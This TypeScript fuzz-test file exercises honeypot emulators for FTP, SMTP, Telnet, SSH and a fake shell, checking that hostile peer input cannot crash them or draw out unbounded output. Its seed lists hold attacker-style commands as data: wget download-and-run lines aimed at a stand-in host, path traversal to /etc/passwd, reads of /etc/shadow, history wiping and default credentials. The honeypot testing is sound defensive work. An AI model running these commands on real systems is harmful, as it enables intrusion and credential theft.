/**
 * The protocol emulators, driven over in-memory sockets: no port is bound and nothing leaves the
 * process. FTP, SMTP and Telnet take a fake socket handed straight to their connection handler;
 * SSH takes one end of a `duplexPair` injected into an ssh2 `Server`, which is exactly what its
 * listener does with an accepted TCP socket.
 *
 * The property a protocol listener must hold is that nothing a peer sends can take the process
 * down: every one of these handlers runs on the event loop beside the HTTP honeypot and the
 * management API, so a throw out of a `data` listener is an uncaught exception that ends all of
 * them. The fake socket emits `data` synchronously, so such a throw lands in `run()` here.
 */
import { EventEmitter } from "node:events";
import type net from "node:net";
import { duplexPair } from "node:stream";
import ssh2, { type Server as ServerType } from "ssh2";
import { FtpHoneypot } from "../../../src/protocols/ftp/index.js";
import { fakeShellOutput } from "../../../src/protocols/shell.js";
import { SmtpHoneypot } from "../../../src/protocols/smtp/index.js";
import { SshHoneypot } from "../../../src/protocols/ssh/index.js";
import { TelnetCodec } from "../../../src/protocols/telnet/codec.js";
import { TelnetHoneypot } from "../../../src/protocols/telnet/index.js";
import type { HoneypotHit } from "../../../src/types.js";
import { check, type FuzzTarget, hash32, mulberry32, mutate } from "../harness.js";

// ssh2 is CommonJS; see src/protocols/ssh/honeypot.ts.
const { Server, utils } = ssh2;

const PEER = "198.51.100.7";

/** The parts of `net.Socket` the emulators use, in memory. */
class FakeSocket extends EventEmitter {
  readonly remoteAddress = PEER;
  readonly remoteFamily = "IPv4";
  readonly remotePort = 40000;
  destroyed = false;
  writableEnded = false;
  bytesRead = 0;
  bytesWritten = 0;
  private closing = false;

  write(data: string | Buffer): boolean {
    if (this.destroyed || this.writableEnded) return false;
    this.bytesWritten += typeof data === "string" ? Buffer.byteLength(data) : data.length;
    return true;
  }

  end(data?: string | Buffer): this {
    if (data !== undefined) this.write(data);
    this.writableEnded = true;
    this.close();
    return this;
  }

  destroy(): this {
    this.destroyed = true;
    this.close();
    return this;
  }

  setTimeout(): this {
    return this;
  }

  setNoDelay(): this {
    return this;
  }

  setKeepAlive(): this {
    return this;
  }

  /** Delivers bytes the way a socket does, synchronously, unless the socket is gone. */
  feed(chunk: Buffer): void {
    if (this.destroyed || this.writableEnded) return;
    this.bytesRead += chunk.length;
    this.emit("data", chunk);
  }

  private close(): void {
    if (this.closing) return;
    this.closing = true;
    queueMicrotask(() => this.emit("close", false));
  }
}

/** Splits `bytes` into the segments a network might deliver, chosen from the bytes themselves. */
function segments(bytes: Buffer): Buffer[] {
  const rand = mulberry32(hash32(bytes.toString("latin1")));
  const out: Buffer[] = [];
  let at = 0;
  while (at < bytes.length) {
    const size = rand() < 0.3 ? 1 + Math.floor(rand() * 8) : 1 + Math.floor(rand() * 2048);
    out.push(bytes.subarray(at, at + size));
    at += size;
  }
  return out;
}

const settle = (): Promise<void> => new Promise((resolve) => setImmediate(resolve));

/** A hit an emulator reported must be one record a store and a sink can take. */
function checkHits(hits: HoneypotHit[], protocol: string): void {
  for (const hit of hits) {
    check(hit.ip === PEER, `${protocol} hit carries ip ${JSON.stringify(hit.ip)}, not the peer's`);
    check(Array.isArray(hit.detections) && hit.detections.length > 0, `${protocol} hit without a detection`);
    const json = JSON.stringify(hit);
    check(typeof json === "string" && JSON.parse(json).id === hit.id, `${protocol} hit does not survive JSON`);
  }
}

interface LineContext<H> {
  honeypot: H;
  hits: HoneypotHit[];
  errors: unknown[];
}

async function driveLines(honeypot: unknown, input: string, encoding: BufferEncoding, ctx: LineContext<unknown>, protocol: string): Promise<void> {
  ctx.hits.length = 0;
  ctx.errors.length = 0;
  const socket = new FakeSocket();
  // The private handler is what `net.createServer` calls with each accepted socket.
  await (honeypot as { handleConnection(socket: net.Socket): Promise<void> }).handleConnection(socket as unknown as net.Socket);
  for (const chunk of segments(Buffer.from(input, encoding))) socket.feed(chunk);
  socket.destroy();
  await settle();
  await settle();
  check(ctx.errors.length === 0, `${protocol} reported an internal error: ${String(ctx.errors[0])}`);
  // Output is bounded by what came in: a reply per line plus the fixed greetings, and the
  // fake shell's longest canned answer per command. Anything more is an amplifier.
  check(socket.bytesWritten <= 64 * 1024 + input.length * 64, `${protocol} wrote ${socket.bytesWritten} bytes for ${input.length} in`);
  checkHits(ctx.hits, protocol);
}

const CRLF = "\r\n";

const FTP_SEEDS = [
  ["USER anonymous", "PASS guest@example.com", "SYST", "PWD", "LIST", "QUIT"].join(CRLF) + CRLF,
  ["USER root", "PASS toor", "USER admin", "PASS admin", "CWD /", "RETR ../../etc/passwd", "STOR x.php"].join(CRLF) + CRLF,
  ["USER a", "PASS b", "PORT 10,0,0,1,4,1", "EPRT |1|203.0.113.9|1025|", "EPRT |2|2001:db8::1|21|", "PASV", "EPSV", "LIST"].join(CRLF) + CRLF,
  ["FEAT", "OPTS UTF8 ON", "AUTH TLS", "TYPE I", "SIZE /etc/shadow", "MDTM x", "NOOP", "HELP", "SITE EXEC id"].join(CRLF) + CRLF,
  "PORT 198,51,100,7,0,21\r\nPORT 256,1,1,1,1,1\r\nPORT 1,2,3\r\nEPRT ||||\r\nEPRT |3|x|y|\r\n",
];
const FTP_DICT = ["USER ", "PASS ", "PORT ", "EPRT ", "|1|", "|2|", ",", "RETR ", "CWD ", "LIST", "QUIT", CRLF, "\n", "\r", "../", "\xff\xf4"];

const SMTP_SEEDS = [
  ["EHLO probe.example", "MAIL FROM:<a@example.net>", "RCPT TO:<victim@elsewhere.example>", "DATA", "Subject: hi", "", "..leading dot", ".", "QUIT"].join(CRLF) + CRLF,
  ["HELO x", "AUTH LOGIN", "dXNlcg==", "cGFzcw==", "AUTH PLAIN AHVzZXIAcGFzcw==", "AUTH PLAIN", "AHUAcA==", "AUTH CRAM-MD5"].join(CRLF) + CRLF,
  ["EHLO a", "VRFY root", "EXPN staff", "RSET", "NOOP", "STARTTLS", "BDAT 10 LAST", "HELP", "QUIT"].join(CRLF) + CRLF,
  ["EHLO a", "MAIL FROM:<>", "RCPT TO:<a@b>", "RCPT TO:<\"quoted@x\"@c>", "DATA", "line", "..", "...", " .", ".", "DATA"].join(CRLF) + CRLF,
];
const SMTP_DICT = ["EHLO ", "MAIL FROM:", "RCPT TO:", "DATA", "\r\n.\r\n", ".", "..", "AUTH ", "PLAIN ", "LOGIN", "<", ">", "@", CRLF, "\n", "=?utf-8?B?", "Subject: "];

const IAC = "\xff";
const TELNET_SEEDS = [
  `${IAC}\xfd\x01${IAC}\xfd\x03${IAC}\xfb\x18${IAC}\xfa\x18\x00xterm-256color${IAC}\xf0root\r\nadmin\r\nls -la\r\nexit\r\n`,
  `root\r\n${IAC}\xff123\r\nsh\r\ncat /proc/cpuinfo\r\n/bin/busybox ECCHI\r\nenable\r\nsystem\r\n`,
  `admin\r\0pass\n\rwget http://203.0.113.9/x.sh; chmod +x x.sh\r\n${IAC}\xf4${IAC}\xfd\x06exit\r\n`,
  `${IAC}\xfa\x18\x00${"A".repeat(300)}${IAC}\xf0${IAC}\xfa${IAC}${IAC}\xf0\r\n`,
];
const TELNET_DICT = [IAC, `${IAC}${IAC}`, `${IAC}\xfa`, `${IAC}\xf0`, `${IAC}\xfd`, `${IAC}\xfb`, "\x18", "\x00", "\r", "\n", "\r\0", "\r\n", "\x7f", "\x08", "\x03", "\x04"];

const SHELL_SEEDS = [
  "uname -a", "cat /proc/cpuinfo", "whoami; id", "/bin/busybox ECCHI", "wget http://203.0.113.9/a.sh -O- | sh",
  "echo $(cat /etc/passwd)", "cd /tmp && chmod 777 x && ./x", "ls -la /root/.ssh", "free -m", "history -c", "export PATH=$PATH:/x",
];
const SHELL_DICT = [";", "&&", "||", "|", "$(", "`", ">", "<", "*", "~", "/bin/busybox ", "cat ", "echo ", "uname ", "-a", "\t", "  "];

function honeypotOptions(ctx: LineContext<unknown>) {
  return {
    port: 0,
    interactive: true,
    acceptOnAttempt: 2,
    onHit: (hit: HoneypotHit) => {
      ctx.hits.push(hit);
    },
    onError: (error: unknown) => {
      ctx.errors.push(error);
    },
  };
}

export const ftpTarget: FuzzTarget<LineContext<FtpHoneypot>> = {
  name: "ftp",
  description: "FTP control channel: commands, line lengths, PORT/EPRT parsing, path traversal, login flow",
  budgetMs: 2_000,
  generate: (rand) => mutate(rand, FTP_SEEDS, { dictionary: FTP_DICT, maxLength: 24_000 }),
  setup() {
    const ctx = { hits: [], errors: [] } as unknown as LineContext<FtpHoneypot>;
    ctx.honeypot = new FtpHoneypot(honeypotOptions(ctx));
    return ctx;
  },
  run: (input, ctx) => driveLines(ctx.honeypot, input, "utf8", ctx, "ftp"),
};

export const smtpTarget: FuzzTarget<LineContext<SmtpHoneypot>> = {
  name: "smtp",
  description: "SMTP: commands, AUTH LOGIN/PLAIN decoding, DATA and dot-stuffing, relay detection",
  budgetMs: 2_000,
  generate: (rand) => mutate(rand, SMTP_SEEDS, { dictionary: SMTP_DICT, maxLength: 24_000 }),
  setup() {
    const ctx = { hits: [], errors: [] } as unknown as LineContext<SmtpHoneypot>;
    ctx.honeypot = new SmtpHoneypot({ ...honeypotOptions(ctx), captureBody: true });
    return ctx;
  },
  run: (input, ctx) => driveLines(ctx.honeypot, input, "utf8", ctx, "smtp"),
};

export const telnetTarget: FuzzTarget<LineContext<TelnetHoneypot>> = {
  name: "telnet",
  description: "Telnet: IAC negotiation and subnegotiation, CR/NUL/LF line endings, login and the fake shell",
  budgetMs: 2_000,
  generate: (rand) => mutate(rand, TELNET_SEEDS, { dictionary: TELNET_DICT, maxLength: 24_000, alphabet: "bytes" }),
  setup() {
    const ctx = { hits: [], errors: [] } as unknown as LineContext<TelnetHoneypot>;
    ctx.honeypot = new TelnetHoneypot(honeypotOptions(ctx));
    return ctx;
  },
  async run(input, ctx) {
    // The codec alone first: whatever it is fed, its replies are only well-formed negotiation
    // (IAC, a verb, an option, or the IAC SB … IAC SE terminal-type request), and never more of
    // them than its ceiling allows.
    const codec = new TelnetCodec();
    let replied = 0;
    for (const chunk of segments(Buffer.from(input, "latin1"))) {
      const { reply } = codec.feed(chunk);
      for (let i = 0; i < reply.length; ) {
        check(reply[i] === 255, `telnet codec reply is not negotiation: ${reply.toString("hex")}`);
        if (reply[i + 1] === 250) {
          const end = reply.indexOf(Buffer.from([255, 240]), i + 2);
          check(end !== -1, `telnet codec subnegotiation is not closed: ${reply.toString("hex")}`);
          i = end + 2;
        } else {
          check(reply[i + 1]! >= 251 && reply[i + 1]! <= 254 && i + 3 <= reply.length, `telnet codec reply is not negotiation: ${reply.toString("hex")}`);
          i += 3;
        }
        replied += 1;
      }
    }
    // 64 answers, a terminal-type answer being two (DO and the SB request).
    check(replied <= 128, `telnet codec sent ${replied} replies, past its ceiling`);
    await driveLines(ctx.honeypot, input, "latin1", ctx, "telnet");
  },
};

export const shellTarget: FuzzTarget = {
  name: "shell",
  description: "The scripted shell shared by SSH, Telnet and FTP-interactive: any command line gets bounded, inert output",
  budgetMs: 250,
  generate: (rand) => mutate(rand, SHELL_SEEDS, { dictionary: SHELL_DICT, maxLength: 8_192 }),
  run(input) {
    const output = fakeShellOutput(input, { hostname: "srv01", user: rand2user(input) });
    check(typeof output === "string", "shell output is not a string");
    check(output.length <= 16_384 + input.length * 2, `shell answered ${output.length} chars to ${input.length}`);
  },
};

/** Alternates root and an ordinary account, so both branches of identity commands run. */
function rand2user(input: string): string {
  return hash32(input) & 1 ? "root" : "deploy";
}

// ── SSH ─────────────────────────────────────────────────────────────────────

interface SshContext {
  server: ServerType;
  hits: HoneypotHit[];
  errors: unknown[];
}

const SSH_SEEDS = [
  "SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13\r\n",
  "SSH-2.0-libssh2_1.10.0\r\n",
  "SSH-2.0-Go\r\n",
  "SSH-1.99-PuTTY_Release_0.80\r\n",
  "SSH-1.5-old\r\n",
  "banner line before the version\r\nanother\r\nSSH-2.0-paramiko_3.4.0\r\n",
  "SSH-2.0-OpenSSH_9.6\r\n\x00\x00\x01\x0c\x0a\x14" + "\x00".repeat(16) + "\x00\x00\x00\x1acurve25519-sha256,ext-info-c\x00\x00\x00\x0bssh-ed25519\x00\x00\x00\x0aaes128-ctr\x00\x00\x00\x0aaes128-ctr\x00\x00\x00\x0dhmac-sha2-256\x00\x00\x00\x0dhmac-sha2-256\x00\x00\x00\x04none\x00\x00\x00\x04none\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00" + "\x00".repeat(10),
  "GET / HTTP/1.1\r\nHost: x\r\n\r\n",
];
const SSH_DICT = ["SSH-2.0-", "SSH-1.99-", "\r\n", "\n", "\x00\x00\x00", "\xff\xff\xff\xff", "\x14", "\x1e", "\x05", "\x15", "curve25519-sha256", ",", "none"];

export const sshTarget: FuzzTarget<SshContext> = {
  name: "ssh",
  description: "SSH pre-authentication: identification strings, pre-version banner lines, malformed binary packets",
  budgetMs: 3_000,
  scaling: false,
  generate: (rand) => mutate(rand, SSH_SEEDS, { dictionary: SSH_DICT, maxLength: 8_192, alphabet: "bytes" }),
  setup() {
    const ctx = { hits: [], errors: [] } as unknown as SshContext;
    const hostKey = utils.generateKeyPairSync("ed25519").private;
    const honeypot = new SshHoneypot({
      port: 0,
      hostKeys: [hostKey],
      onHit: (hit) => {
        ctx.hits.push(hit);
      },
      onError: (error) => {
        ctx.errors.push(error);
      },
    });
    // The listener's own construction, without binding: see SshHoneypot.listen().
    const handleClient = (honeypot as unknown as { handleClient(client: unknown, ip: string, version?: string): Promise<void> }).handleClient.bind(honeypot);
    ctx.server = new Server({ hostKeys: [hostKey], ident: "OpenSSH_8.4" }, (client, info) => void handleClient(client, info.ip, info.header?.identRaw));
    return ctx;
  },
  async run(input, ctx) {
    ctx.hits.length = 0;
    ctx.errors.length = 0;
    const [peer, ours] = duplexPair();
    Object.assign(ours, { remoteAddress: PEER, remoteFamily: "IPv4", remotePort: 40000 });
    peer.on("error", () => undefined);
    ours.on("error", () => undefined);
    peer.on("data", () => undefined);
    const closed = new Promise<void>((resolve) => {
      ours.once("close", () => resolve());
      // Not unref'd: in a worker this timer may be the only thing keeping the loop alive.
      setTimeout(resolve, 40);
    });
    ctx.server.injectSocket(ours as unknown as net.Socket);
    for (const chunk of segments(Buffer.from(input, "latin1"))) peer.write(chunk);
    peer.end();
    await closed;
    ours.destroy();
    peer.destroy();
    await settle();
    check(ctx.errors.length === 0, `ssh reported an internal error: ${String(ctx.errors[0])}`);
    checkHits(ctx.hits, "ssh");
  },
};
